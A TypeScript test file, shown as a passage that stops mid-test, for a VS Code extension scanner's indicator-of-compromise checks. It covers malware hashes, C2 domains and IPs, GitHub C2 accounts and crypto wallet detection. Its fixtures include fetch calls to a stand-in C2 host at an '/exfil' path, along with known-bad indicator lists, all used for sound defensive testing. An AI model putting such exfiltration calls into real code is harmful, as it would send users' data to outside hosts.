import { extensionId } from "#internal/scanner/utils.js";
import { extractHashes } from "#internal/scanner/extractors/hashes.js";
import { extractIocs, isInsideLongBase64Run } from "#internal/scanner/extractors/ioc.js";
import { makeContents as extensionContents, makeZooData } from "#internal/test-support/fixtures.js";
import { createHash, X509Certificate } from "node:crypto";
import { describe, expect, it } from "vitest";
import { performance } from "node:perf_hooks";
import type { IocObservation, VsixContents } from "#internal/scanner/types.js";
import {
  checkDomains,
  checkGithubC2,
  checkHashes,
  checkIocs,
  checkIps,
  checkWallets,
  isLikelySolanaAddress,
  isValidBitcoinAddress,
} from "#internal/scanner/checks/ioc.js";

function makeContents(files: Record<string, string>): VsixContents {
  return makeContentsWithPublisher(files, "test", "test");
}

function evidence(contents: VsixContents): {
  extension: { id: string };
  observations: IocObservation[];
} {
  return {
    extension: { id: extensionId(contents.manifest) },
    observations: [...extractHashes(contents), ...extractIocs(contents)],
  };
}

function makeWalletBlob(wallet: string, pad = 600): string {
  return `"${"A".repeat(pad)}+${wallet}/${"A".repeat(pad)}"`;
}

// A generated X.509 certificate whose Base64 contains a wallet-shaped fragment.
const TEST_CERTIFICATE = `-----BEGIN CERTIFICATE-----
MIIDLTCCAhWgAwIBAgIUEqUPd+SIXPKmCSSUwfC5p91V4xowDQYJKoZIhvcNAQEL
BQAwJjEkMCIGA1UEAwwbdnNpeC1hdWRpdCB0ZXN0IGNlcnRpZmljYXRlMB4XDTI2
MTAzMTIwMjUwM1oXDTI3MTAzMTIwMjUwM1owJjEkMCIGA1UEAwwbdnNpeC1hdWRp
dCB0ZXN0IGNlcnRpZmljYXRlMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKC
AQEAoqwFYTitqKh1lzm885UEZnlVVyUWBb9agaApESlM6EY/3rkLGPgpST/GeNks
GsTGLDoW2NOeo80DTef9ov3h9NKNMiIkEPGkr/+nlc77Fx8WeQ5tcQ487j5d4vRr
BcCHq15yaa7iztlex7eJbP2Z7HxPXnSxNtGiMxHZiSvuVHpuPrBt1IvccqE6rCZ0
h9Gq5fbag6qcjEyLJ41Hj8ANgviDYWm49Ty0U3D15NnNhRR1FSYGLTvAsBsiG7Yr
do2I5czTr7R90Sa89l5YpSO9Sdo6WEZi/zhifqVcoYha3uF7BYFQ+pVXZihGv6Qg
sgpaL3SRJt6OZKjo8J9zqLz5LwIDAQABo1MwUTAdBgNVHQ4EFgQUUmTblVZD1A4c
PWrDbmgq7F/24gMwHwYDVR0jBBgwFoAUUmTblVZD1A4cPWrDbmgq7F/24gMwDwYD
VR0TAQH/BAUwAwEB/zANBgkqhkiG9w0BAQsFAAOCAQEAR2aFZtxEptPvGh7g13jx
wF5mGcvqDdUBHn0voTZlM5suA9AsrrWYH9lq3GTqu4rFVSTUEZ9UL9p42Ec/EgKX
0+NjbOKYDp6wUNbl6Jk23csamTofncrgIz4HbpnxA1xk5/rwrXsSDpvgNwtANP59
UZk/iJPpZ9DUuh9tEJwweJsxO6cT/+jaAUKG5Xnb9VgBxt7NNGt4VcZzaU3Kz9kR
N4x+tfGgJpsOO1I9e2M5n2jLLEYKC4eLrqP02sOZmhm7ixPSAXaXMrUNiEL+b86d
6bOcOhG1QYX9BVDPG5qsMpBrY3kX3oFauUMslr3T8vvUqRhhJbF664YyXCvGSpGS
Hg==
-----END CERTIFICATE-----`;

function makeContentsWithPublisher(
  files: Record<string, string>,
  publisher: string,
  name: string,
): VsixContents {
  const manifest = { name, publisher, version: "1.0.0" };
  return extensionContents({ "package.json": JSON.stringify(manifest), ...files }, manifest);
}

describe("checkHashes", () => {
  it("detects known malware hash", () => {
    const contents = makeContents({ "malware.js": "malicious code" });
    // Get hash of the malware.js file content
    const malwareHash = "69d58c3edfcb35a3b17e38b0ed3c86e8a5f5e5d0c7e9b8d7b4a3b2c1d0e9f8a7";
    const knownHashes = new Set([malwareHash]);

    // Compute the actual hash of "malicious code"
    const actualHash = createHash("sha256").update("malicious code").digest("hex");
    knownHashes.add(actualHash);

    const findings = checkHashes(extractHashes(contents), knownHashes);
    expect(findings.some((f) => f.id === "KNOWN_MALWARE_HASH")).toBe(true);
    expect(findings[0]?.severity).toBe("critical");
  });

  it("does not flag unknown files", () => {
    const contents = makeContents({ "clean.js": "clean code" });
    const knownHashes = new Set([
      "0000000000000000000000000000000000000000000000000000000000000000",
    ]);

    const findings = checkHashes(extractHashes(contents), knownHashes);
    expect(findings).toHaveLength(0);
  });
});

describe("checkDomains", () => {
  it("detects known C2 domain in JS file", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://evil-c2.example.com/exfil")',
    });
    const knownDomains = new Set(["evil-c2.example.com"]);

    const findings = checkDomains(extractIocs(contents), knownDomains);
    expect(findings.some((f) => f.id === "KNOWN_C2_DOMAIN")).toBe(true);
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.metadata?.["domain"]).toBe("evil-c2.example.com");
  });

  it("detects domain in JSON file", () => {
    const contents = makeContents({
      "config.json": '{"url": "https://malware.badsite.net/api"}',
    });
    const knownDomains = new Set(["malware.badsite.net"]);

    const findings = checkDomains(extractIocs(contents), knownDomains);
    expect(findings.some((f) => f.id === "KNOWN_C2_DOMAIN")).toBe(true);
  });

  it("checks known domains in files regardless of their extension", () => {
    const contents = makeContents({
      "image.png": "evil-c2.example.com",
    });
    const knownDomains = new Set(["evil-c2.example.com"]);

    const findings = checkDomains(extractIocs(contents), knownDomains);
    expect(findings).toMatchObject([{ id: "KNOWN_C2_DOMAIN", location: { file: "image.png" } }]);
  });

  it("does not flag unknown domains", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://api.github.com/repos")',
    });
    const knownDomains = new Set(["evil-c2.example.com"]);

    const findings = checkDomains(extractIocs(contents), knownDomains);
    expect(findings).toHaveLength(0);
  });

  it("skips domain matching when no known domains are configured", () => {
    const contents = makeContents({
      "large.js": "A".repeat(100_000),
    });

    const observations = extractIocs(contents);
    const start = performance.now();
    const findings = checkDomains(observations, new Set());

    expect(findings).toHaveLength(0);
    expect(performance.now() - start).toBeLessThan(100);
  });

  it("handles long encoded tokens while still finding known domains", () => {
    const contents = makeContents({
      "large.js": `${"A".repeat(100_000)}\nfetch("https://evil-c2.example.com/exfil")`,
    });
    const knownDomains = new Set(["evil-c2.example.com"]);

    const findings = checkDomains(extractIocs(contents), knownDomains);

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["domain"]).toBe("evil-c2.example.com");
  });
});

describe("checkIps", () => {
  it("detects known C2 IP address", () => {
    const contents = makeContents({
      "extension.js": 'const server = "185.234.123.45:8080";',
    });
    const knownIps = new Set(["185.234.123.45"]);

    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings.some((f) => f.id === "KNOWN_C2_IP")).toBe(true);
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.metadata?.["ip"]).toBe("185.234.123.45");
  });

  it("ignores private/localhost IPs", () => {
    const contents = makeContents({
      "extension.js": 'const local = "127.0.0.1"; const private = "192.168.1.1";',
    });
    const knownIps = new Set(["127.0.0.1", "192.168.1.1"]);

    const findings = checkIps(extractIocs(contents), knownIps);
    // These should be filtered out by isValidIp
    expect(findings).toHaveLength(0);
  });

  it("does not flag unknown IPs", () => {
    const contents = makeContents({
      "extension.js": 'const api = "8.8.8.8";',
    });
    const knownIps = new Set(["185.234.123.45"]);

    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("skips IP matching when no known IPs are configured", () => {
    const contents = makeContents({
      "large.js": "8.8.8.8 ".repeat(10_000),
    });

    const findings = checkIps(extractIocs(contents), new Set());

    expect(findings).toHaveLength(0);
  });
});

describe("checkIps private/reserved range filtering", () => {
  it("filters 0.x.x.x range", () => {
    const contents = makeContents({
      "extension.js": 'const a = "0.1.2.3";',
    });
    const knownIps = new Set(["0.1.2.3"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("filters full 127.0.0.0/8 loopback range", () => {
    const contents = makeContents({
      "extension.js": 'const a = "127.0.0.1"; const b = "127.1.2.3";',
    });
    const knownIps = new Set(["127.0.0.1", "127.1.2.3"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("filters 169.254.x.x link-local range", () => {
    const contents = makeContents({
      "extension.js": 'const a = "169.254.1.1";',
    });
    const knownIps = new Set(["169.254.1.1"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("filters 172.16.0.0/12 range", () => {
    const contents = makeContents({
      "extension.js": [
        'const a = "172.16.0.1";',
        'const b = "172.20.0.1";',
        'const c = "172.31.255.255";',
      ].join("\n"),
    });
    const knownIps = new Set(["172.16.0.1", "172.20.0.1", "172.31.255.255"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("does not filter 172.15.x.x or 172.32.x.x", () => {
    const contents = makeContents({
      "extension.js": 'const a = "172.15.0.1"; const b = "172.32.0.1";',
    });
    const knownIps = new Set(["172.15.0.1", "172.32.0.1"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(2);
  });

  it("filters multicast 224.0.0.0/4 range", () => {
    const contents = makeContents({
      "extension.js": [
        'const a = "224.0.0.1";',
        'const b = "239.255.255.255";',
        'const c = "240.0.0.1";',
      ].join("\n"),
    });
    const knownIps = new Set(["224.0.0.1", "239.255.255.255", "240.0.0.1"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("filters 255.255.255.255 broadcast", () => {
    const contents = makeContents({
      "extension.js": 'const a = "255.255.255.255";',
    });
    const knownIps = new Set(["255.255.255.255"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(0);
  });

  it("does not filter public IPs", () => {
    const contents = makeContents({
      "extension.js": [
        'const a = "8.8.8.8";',
        'const b = "185.234.123.45";',
        'const c = "1.1.1.1";',
        'const d = "223.255.255.255";',
      ].join("\n"),
    });
    const knownIps = new Set(["8.8.8.8", "185.234.123.45", "1.1.1.1", "223.255.255.255"]);
    const findings = checkIps(extractIocs(contents), knownIps);
    expect(findings).toHaveLength(4);
  });
});

describe("checkWallets", () => {
  it("detects Bitcoin wallet address", () => {
    const contents = makeContents({
      "extension.js": `const addr = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("CRYPTO_WALLET_DETECTED");
    expect(findings[0]?.severity).toBe("high");
    expect(findings[0]?.metadata?.["currency"]).toBe("BTC");
  });

  it("detects Ethereum wallet address", () => {
    const contents = makeContents({
      "extension.js": `const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("CRYPTO_WALLET_DETECTED");
    expect(findings[0]?.metadata?.["currency"]).toBe("ETH");
  });

  it("detects Solana wallet address", () => {
    const contents = makeContents({
      "extension.js": `const sol = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("CRYPTO_WALLET_DETECTED");
    expect(findings[0]?.metadata?.["currency"]).toBe("SOL");
  });

  describe("npm lockfile integrity", () => {
    const wallet = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";
    const digest = wallet + Buffer.alloc(64, 255).toString("base64").slice(wallet.length);
    const integrity = "sha512-" + digest;
    const entry = { version: "1.0.0", integrity };
    const packages = { "node_modules/@scope/lib": entry };
    const dependencies = { lib: { version: "2.0.0", dependencies: { child: entry } } };
    const lock = JSON.stringify({ lockfileVersion: 3, packages });

    it.each([
      ["package-lock.json", { lockfileVersion: 1, dependencies }, 1],
      ["npm-shrinkwrap.json", { packages, dependencies, lockfileVersion: 2 }, 2],
      ["nested/src/package-lock.json", { lockfileVersion: 3, packages }, 1],
    ] as const)("retains digest candidates and known-wallet alerts in %s", (file, data, count) => {
      const live = evidence(makeContents({ [file]: JSON.stringify(data) }));
      const saved = JSON.parse(JSON.stringify(live)) as typeof live;
      const candidates = saved.observations.filter((o) => o.kind === "wallet-candidate");
      expect(candidates).toHaveLength(count);
      for (const candidate of candidates)
        expect(candidate).toMatchObject({ value: wallet, encoded: true });
      expect(checkWallets(saved, new Set())).toEqual([]);
      expect(checkWallets(saved, new Set([wallet]))).toMatchObject([
        { id: "KNOWN_MALWARE_WALLET", location: { file } },
      ]);
    });

    it("uses the exact source span, even with Unicode and identical strings on one line", () => {
      const text = JSON.stringify({
        name: "🧪é",
        lockfileVersion: 3,
        packages,
        metadata: { integrity },
      });
      const input = evidence(makeContents({ "package-lock.json": text }));
      expect(input.observations.filter((o) => o.kind === "wallet-candidate")).toMatchObject([
        { encoded: true, location: { column: text.indexOf(wallet) + 1 } },
        { encoded: false, location: { column: text.lastIndexOf(wallet) + 1 } },
      ]);
      expect(checkWallets(input, new Set())).toMatchObject([{ id: "CRYPTO_WALLET_DETECTED" }]);
    });

    it("reports a later standalone occurrence of the same wallet at its own line", () => {
      const text = lock.slice(0, -1) + ',\r\n"address":"' + wallet + '"}';
      const input = evidence(makeContents({ "package-lock.json": text }));
      expect(checkWallets(input, new Set())).toMatchObject([
        { id: "CRYPTO_WALLET_DETECTED", location: { line: 2 } },
      ]);
    });

    it("keeps a second match at the end of a digest and handles different wallet patterns", () => {
      const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";
      const sha384 = "sha384-" + "/".repeat(64 - eth.length) + eth;
      const text = JSON.stringify({
        lockfileVersion: 3,
        packages: {
          ...packages,
          "node_modules/other": { integrity: sha384, version: "2.0.0" },
        },
      });
      const input = evidence(makeContents({ "package-lock.json": text }));
      expect(input.observations.filter((o) => o.kind === "wallet-candidate")).toMatchObject([
        { value: eth, encoded: true },
        { value: wallet, encoded: true },
      ]);
      expect(checkWallets(input, new Set())).toEqual([]);
    });

    it.each([
      ["a different filename", "other-package-lock.json", lock],
      ["a different key", "package-lock.json", lock.replace("integrity", "note")],
      ["an unrelated object", "package-lock.json", lock.replace("packages", "metadata")],
      ["the root package", "package-lock.json", lock.replace("node_modules/@scope/lib", "")],
      ["a missing package version", "package-lock.json", lock.replace("version", "note")],
      ["a missing lockfile version", "package-lock.json", lock.replace("lockfileVersion", "x")],
      ["an unsupported format", "package-lock.json", lock.replace('Version":3', 'Version":4')],
      ["an array", "package-lock.json", JSON.stringify({ lockfileVersion: 3, packages: [entry] })],
      ["an overwritten digest", "package-lock.json", lock.replace('=="', '==","integrity":null')],
      ["an overwritten package table", "package-lock.json", lock.slice(0, -1) + ',"packages":{}}'],
      [
        "excessive nesting",
        "package-lock.json",
        lock.slice(0, -1) + ',"x":' + "[".repeat(128) + "]".repeat(128) + "}",
      ],
      ["invalid JSON after the digest", "package-lock.json", lock.slice(0, -1)],
      ["a second JSON document", "package-lock.json", lock + "{}"],
      ["the wrong digest size", "package-lock.json", lock.replace("sha512", "sha384")],
      ["an unknown algorithm", "package-lock.json", lock.replace("sha512", "sha999")],
      ["invalid padding bits", "package-lock.json", lock.replace("w==", "x==")],
      ["missing padding", "package-lock.json", lock.replace("==", "")],
      ["escaped digest text", "package-lock.json", lock.replace("sha512-", "\\u0073ha512-")],
      ["extra text", "package-lock.json", lock.replace(integrity, integrity + " trailing")],
    ])("keeps generic findings for %s", (_, file, text) => {
      const input = evidence(makeContents({ [file]: text }));
      expect(checkWallets(input, new Set())).toMatchObject([{ id: "CRYPTO_WALLET_DETECTED" }]);
    });
  });

  it.each(["\n", "\r\n"])("ignores certificate Base64 fragments with newline %j", (newline) => {
    const contents = makeContents({
      "extension.js": `const pem = \`${TEST_CERTIFICATE.replaceAll("\n", newline)}\`;`,
    });

    expect(checkWallets(evidence(contents), new Set())).toEqual([]);
  });

  it("reports a wallet in auxiliary data appended to an accepted certificate", () => {
    const wallet = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";
    const certificate = new X509Certificate(TEST_CERTIFICATE);
    // Alias and key-ID auxiliary fields are accepted outside the certificate's DER bytes.
    const auxiliary = Buffer.concat([
      Buffer.from([0x30, 78, 0x0c, 41]),
      Buffer.from("A".repeat(41)),
      Buffer.from([0x04, 33]),
      Buffer.from(wallet, "base64"),
    ]);
    const encoded = Buffer.concat([certificate.raw, auxiliary]).toString("base64");
    const body = (encoded.match(/.{1,64}/g) ?? []).join("\n");
    const pem = `-----BEGIN CERTIFICATE-----\n${body}\n-----END CERTIFICATE-----`;
    expect(new X509Certificate(pem).raw.equals(certificate.raw)).toBe(true);
    expect(pem).toContain(`\n${wallet}\n`);
    const findings = checkWallets(
      evidence(makeContents({ "extension.js": `const pem = \`${pem}\`;` })),
      new Set(),
    );
    expect(findings.find((finding) => finding.metadata?.["wallet"] === wallet)).toMatchObject({
      id: "CRYPTO_WALLET_DETECTED",
      severity: "high",
    });
  });

  it("detects a wallet used outside a PEM certificate after the same fragment inside it", () => {
    const wallet = "jaAUKG5Xnb9VgBxt7NNGt4VcZzaU3Kz9kR";
    const contents = makeContents({
      "extension.js": `const pem = \`${TEST_CERTIFICATE}\`;\n` + `const payout = "${wallet}";`,
    });

    const findings = checkWallets(evidence(contents), new Set());
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["wallet"]).toBe(wallet);
    expect(findings[0]?.location?.line).toBe(TEST_CERTIFICATE.split("\n").length + 1);
  });

  it("still reports a known malicious wallet inside a PEM certificate", () => {
    const wallet = "jaAUKG5Xnb9VgBxt7NNGt4VcZzaU3Kz9kR";
    const contents = makeContents({
      "extension.js": `const pem = \`${TEST_CERTIFICATE}\`;`,
    });

    const findings = checkWallets(evidence(contents), new Set([wallet]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("KNOWN_MALWARE_WALLET");
  });

  it("does not suppress a wallet inside a fake PEM certificate", () => {
    const wallet = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";
    const contents = makeContents({
      "extension.js": `const pem = \`-----BEGIN CERTIFICATE-----\n${wallet}\n-----END CERTIFICATE-----\`;`,
    });

    const findings = checkWallets(evidence(contents), new Set());
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["wallet"]).toBe(wallet);
  });

  it("escalates known malicious wallet to critical", () => {
    const knownWallet = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";
    const contents = makeContents({
      "extension.js": `const payout = "${knownWallet}";`,
    });
    const knownWallets = new Set([knownWallet]);

    const findings = checkWallets(evidence(contents), knownWallets);

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("KNOWN_MALWARE_WALLET");
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.metadata?.["knownMalicious"]).toBe(true);
  });

  it("skips non-scannable files", () => {
    const contents = makeContents({
      "image.png": "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(0);
  });
});

describe("checkIocs", () => {
  it.each(["binding.node", "payload.dat", "icon.png"])(
    "retains known network indicators and byte offsets in %s",
    (file) => {
      const bytes = Buffer.from(
        [
          "\xff",
          "https://evil.example.com",
          "185.234.123.45",
          "https://github.com/eviluser/repo/",
        ].join("\0"),
        "latin1",
      );
      const contents = makeContents({});
      contents.files.set(file, bytes);
      const findings = checkIocs(
        evidence(contents),
        makeZooData({
          domains: new Set(["evil.example.com"]),
          ips: new Set(["185.234.123.45"]),
          githubC2Accounts: new Set(["eviluser"]),
        }),
      );
      const domain = findings.find((finding) => finding.id === "KNOWN_C2_DOMAIN");
      const ip = findings.find((finding) => finding.id === "KNOWN_C2_IP");
      const github = findings.find((finding) => finding.id === "KNOWN_GITHUB_C2");
      expect(domain?.location).toEqual({ file, byteOffset: bytes.indexOf("evil.example.com") });
      expect(ip?.location).toEqual({ file, byteOffset: bytes.indexOf("185.234.123.45") });
      expect(github?.location).toEqual({ file, byteOffset: bytes.indexOf("github.com/eviluser/") });
    },
  );
  it("combines all IOC checks", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://evil.example.com"); const ip = "185.234.123.45";',
    });
    const zooData = makeZooData({
      domains: new Set(["evil.example.com"]),
      ips: new Set(["185.234.123.45"]),
    });

    const findings = checkIocs(evidence(contents), zooData);
    expect(findings.some((f) => f.id === "KNOWN_C2_DOMAIN")).toBe(true);
    expect(findings.some((f) => f.id === "KNOWN_C2_IP")).toBe(true);
  });

  it("returns empty for clean extension", () => {
    const contents = makeContents({
      "extension.js": 'console.log("hello world");',
    });
    const zooData = makeZooData({
      domains: new Set(["evil.example.com"]),
      ips: new Set(["185.234.123.45"]),
      hashes: new Set(["0000000000000000000000000000000000000000000000000000000000000000"]),
    });

    const findings = checkIocs(evidence(contents), zooData);
    expect(findings).toHaveLength(0);
  });
});

describe("isLikelySolanaAddress", () => {
  it("returns true for real Solana addresses with digits distributed throughout", () => {
    // Real SOL address with digits distributed
    expect(isLikelySolanaAddress("FvGoyLXBSPu2pwx788zuWdCtWX7Hy9mwk")).toBe(true);
    expect(isLikelySolanaAddress("BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC")).toBe(true);
    // Address with digits early in string
    expect(isLikelySolanaAddress("9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM")).toBe(true);
  });

  it("returns false for camelCase JS identifiers without digits", () => {
    // Common VS Code API identifiers that triggered false positives
    expect(isLikelySolanaAddress("registerDocumentSemanticTokensProvider")).toBe(false);
    expect(isLikelySolanaAddress("createDiagnosticCollection")).toBe(false);
    expect(isLikelySolanaAddress("onDidChangeConfiguration")).toBe(false);
    expect(isLikelySolanaAddress("executeDocumentSymbolProvider")).toBe(false);
  });

  it("returns false for identifiers with only trailing digits", () => {
    // JS identifiers with trailing numbers (e.g., Type2, Handler3)
    expect(isLikelySolanaAddress("DidChangeConfigurationNotification2")).toBe(false);
    expect(isLikelySolanaAddress("DocumentSymbolRequest1")).toBe(false);
    expect(isLikelySolanaAddress("CompletionItemKind25")).toBe(false);
  });

  it("returns false for strings with only one digit", () => {
    expect(isLikelySolanaAddress("registerDocument1SemanticTokensProvider")).toBe(false);
    expect(isLikelySolanaAddress("abc1defghijklmnopqrstuvwxyzabcdefgh")).toBe(false);
  });

  it("returns false for lowercase hex strings (git hashes, checksums)", () => {
    // Git commit hashes (40 hex chars)
    expect(isLikelySolanaAddress("7751e69b615c6eca6f783a81e292a55725af6b85")).toBe(false);
    expect(isLikelySolanaAddress("85d8f7c97ae473ccb9473f6c8d27e4ec957f4be1")).toBe(false);
    // Shorter integrity checksums
    expect(isLikelySolanaAddress("e69de29bb2d1d6434b8b29ae775ad8c2e48c5391")).toBe(false);
    expect(isLikelySolanaAddress("82f85941b4acf562dfb6bb4d69f2d842")).toBe(false);
  });

  it("returns false for identifiers without uppercase letters", () => {
    // Pure lowercase strings should be rejected
    expect(isLikelySolanaAddress("fromcertificatewithsha256thumbprint")).toBe(false);
    expect(isLikelySolanaAddress("pubbbf48e6d78dae54bceaa4acf463299bf")).toBe(false);
  });

  it("returns false for low-entropy repeating patterns", () => {
    // Base64 of UTF-8 ellipsis: ".." repeated
    expect(isLikelySolanaAddress("Li4uLi4uLi4uLi4uLi4uLi4uLi4uLi4uLi4u")).toBe(false);
    // Base64 of underscores
    expect(isLikelySolanaAddress("X19fX19fX19fX19fX19fX19fX19fX19f")).toBe(false);
    // Base64 of em-dash repeating
    expect(isLikelySolanaAddress("4oCU4oCU4oCU4oCU4oCU4oCU4oCU4oCU")).toBe(false);
    // Base64 of CJK characters
    expect(isLikelySolanaAddress("5peg56CB5LiN5Y2h6auY5riF5YWN6LS5")).toBe(false);
  });

  it("returns false for English-like camelCase identifiers that contain digits", () => {
    // Mixed-case identifiers with sparse digits should be rejected
    expect(isLikelySolanaAddress("fromCertificateWithSha256Thumbprint")).toBe(false);
    expect(isLikelySolanaAddress("JediPython27NotSupportedDiagnosticService")).toBe(false);
    expect(isLikelySolanaAddress("doNotShowPython36DebugDeprecatedAgain")).toBe(false);
  });
});

describe("isValidBitcoinAddress", () => {
  // Bitcoin Core src/test/data/key_io_valid.json mainnet and testnet4 vectors.
  it.each([
    ["1FsSia9rv4NeEwvJ2GvXrX7LyxYspbN2mo", true],
    ["36j4NfKv6Akva9amjWrLG6MuSQym1GuEmm", true],
    ["mzK2FFDEhxqHcmrJw1ysqFkVyhUULo45hZ", false],
    ["2NC2hEhe28ULKAJkW5MjZ3jtTMJdvXmByvK", false],
  ])("validates the network version of %s", (address, expected) => {
    expect(isValidBitcoinAddress(address)).toBe(expected);
  });

  it("rejects invalid Base58 characters at every address position", () => {
    for (const address of [
      "1FsSia9rv4NeEwvJ2GvXrX7LyxYspbN2mo",
      "36j4NfKv6Akva9amjWrLG6MuSQym1GuEmm",
    ]) {
      for (let index = 0; index < address.length; index++) {
        const malformed = `${address.slice(0, index)}0${address.slice(index + 1)}`;
        expect(isValidBitcoinAddress(malformed)).toBe(false);
      }
    }
  });

  it("accepts real P2PKH addresses (start with 1)", () => {
    // Satoshi's genesis block address
    expect(isValidBitcoinAddress("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa")).toBe(true);
    // Another well-known address
    expect(isValidBitcoinAddress("1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2")).toBe(true);
  });

  it("accepts real P2SH addresses (start with 3)", () => {
    expect(isValidBitcoinAddress("3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy")).toBe(true);
    expect(isValidBitcoinAddress("3P14159f73E4gFr7JterCCQh9QjiTjiZrG")).toBe(true);
  });

  it("rejects strings with valid Base58 charset but no checksum", () => {
    // Actual false positives from minified-JS scans
    expect(isValidBitcoinAddress("1AAAAAAAAAAACAAAAAAAAAAAAAAQP")).toBe(false);
    expect(isValidBitcoinAddress("1AAAAAAAAAAAAAAAAAAAAAAAAAAAN")).toBe(false);
    expect(isValidBitcoinAddress("3wAAAAAAAAAAAAAAAAAAAAAAAAAAQP")).toBe(false);
    expect(isValidBitcoinAddress("3wAAAAAAAAAAAAAAAAAAAAAAAAAQ7")).toBe(false);
    expect(isValidBitcoinAddress("33BAQEBAQEBAQEBAQEAgAAAAAAAAQK")).toBe(false);
    expect(isValidBitcoinAddress("31AAAAAAAAAAAAAAAAAAAAAAAABAz")).toBe(false);
  });

  it("rejects mutated valid addresses (checksum corruption)", () => {
    // Real address with one char flipped: should fail checksum
    expect(isValidBitcoinAddress("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb")).toBe(false);
  });

  it("rejects empty and malformed inputs", () => {
    expect(isValidBitcoinAddress("")).toBe(false);
    // Contains '0' which is not in Base58 alphabet
    expect(isValidBitcoinAddress("1A1zP0eP5QGefi2DMPTfTL5SLmv7DivfNa")).toBe(false);
  });

  it("rejects inputs outside the legacy length range without BigInt work", () => {
    // Real legacy addresses are 26–35 chars; anything outside should
    // short-circuit before base58Decode runs.
    expect(isValidBitcoinAddress("1A1zP1eP")).toBe(false); // too short
    expect(isValidBitcoinAddress("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa1A1zP1eP5QGefi2DMPTfTL")).toBe(
      false,
    ); // too long
  });
});

describe("checkWallets BTC validation", () => {
  it("does not reclassify a Bitcoin checksum failure as a Solana wallet", () => {
    const contents = makeContents({
      "extension.js": 'const wallet = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb";',
    });

    expect(checkWallets(evidence(contents), new Set())).toEqual([]);
  });

  it("filters out garbage Base58 substrings in minified JS", () => {
    const contents = makeContents({
      // Real false positives observed in Copilot Chat extension bundle
      "extension.js":
        'const x = "1AAAAAAAAAAACAAAAAAAAAAAAAAQP";' +
        'const y = "3wAAAAAAAAAAAAAAAAAAAAAAAAAAQP";' +
        'const z = "33BAQEBAQEBAQEBAQEAgAAAAAAAAQK";',
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(0);
  });

  it("still detects real BTC addresses next to garbage", () => {
    const contents = makeContents({
      "extension.js":
        'const real = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";' +
        'const garbage = "1AAAAAAAAAAACAAAAAAAAAAAAAAQP";',
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["currency"]).toBe("BTC");
    expect(findings[0]?.metadata?.["wallet"]).toBe("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa");
  });
});

describe("checkWallets base64 runs", () => {
  const btc = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
  const sol = "BjVeAjPrSKFiingBn4vZvghsGj9KCE8AJVtbc9S8o8SC";

  it("classifies generated Base64 contexts by the length of the containing run", () => {
    const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=";
    const lengths = [0, 1, 32, 499, 500, 998, 999, 1000, 1001];
    const padding = alphabet.repeat(16);
    for (const left of lengths) {
      for (const right of lengths) {
        const content = `!${padding.slice(0, left)}${btc}${padding.slice(0, right)}!`;
        const start = left + 1;
        expect(isInsideLongBase64Run(content, start, start + btc.length)).toBe(
          left + btc.length + right >= 1000,
        );
      }
    }
  });

  it.each([
    [999, 1],
    [1000, 0],
    [1001, 0],
  ])("reports %s-character base64 runs with %s findings", (length, expected) => {
    const padding = "A".repeat(length - btc.length - 2);
